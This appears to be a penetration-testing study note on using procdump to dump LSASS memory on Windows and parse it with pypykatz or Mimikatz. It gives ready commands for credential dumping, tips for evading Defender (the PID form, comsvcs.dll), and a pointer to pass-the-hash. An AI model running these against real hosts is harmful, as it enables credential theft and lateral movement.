# procdump

## When

You have local admin on a Windows host and need a memory dump of a process, usually `lsass.exe`, without uploading Mimikatz.

## Goal

Write the process memory to a `.dmp` file, then parse it offline with pypykatz or Mimikatz.

## Usage

```cmd
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

> `-ma` writes a full dump (all memory), `-accepteula` skips the EULA prompt, which otherwise blocks a non-interactive shell.

```cmd
tasklist /fi "imagename eq lsass.exe"
procdump.exe -accepteula -ma <PID> C:\Windows\Temp\lsass.dmp
```

> Use the PID when Defender blocks the dump by process name. This is the most common workaround.

```cmd
procdump.exe -accepteula -ma <process>.exe C:\Windows\Temp\<process>.dmp
```

> Works on any process, not only LSASS: useful for a process holding credentials or a config in memory.

## Flags

```text
-accepteula     accept the EULA, required in a non-interactive shell
-ma             full dump, all memory
-mp             mini plus dump, smaller
-mm             mini dump
-o              overwrite an existing file
-w              wait for the process to start
-e              write a dump when the process crashes
```

> `-ma` is the one to use for credentials: a mini dump may not contain the LSASS secrets.

## Parse the dump

```shell
pypykatz lsa minidump lsass.dmp
```

> Parses the file on Kali, without running anything else on the target. See [[pypykatz|pypykatz]].

```powershell
.\mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" exit
```

> Same with Mimikatz on a Windows host you control.

## Notes

```text
Needs local admin or SYSTEM        # SeDebugPrivilege
AV/EDR often flags procdump        # use the PID form, or comsvcs.dll
Credential Guard blocks the dump   # LSASS is protected
Delete the .dmp afterwards         # it contains every hash on the host
```

> If `procdump` is blocked entirely, use `rundll32 comsvcs.dll, MiniDump <PID> <file> full`. See [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]] for the full set of methods.

## Next

| Finding | Go to |
| --- | --- |
| Dump written | parse it with pypykatz or Mimikatz |
| NTLM hash extracted | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| procdump blocked | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] for alternatives |
| Need a remote dump | [[lsassy\|lsassy]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[pypykatz|pypykatz]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[lsassy|lsassy]]
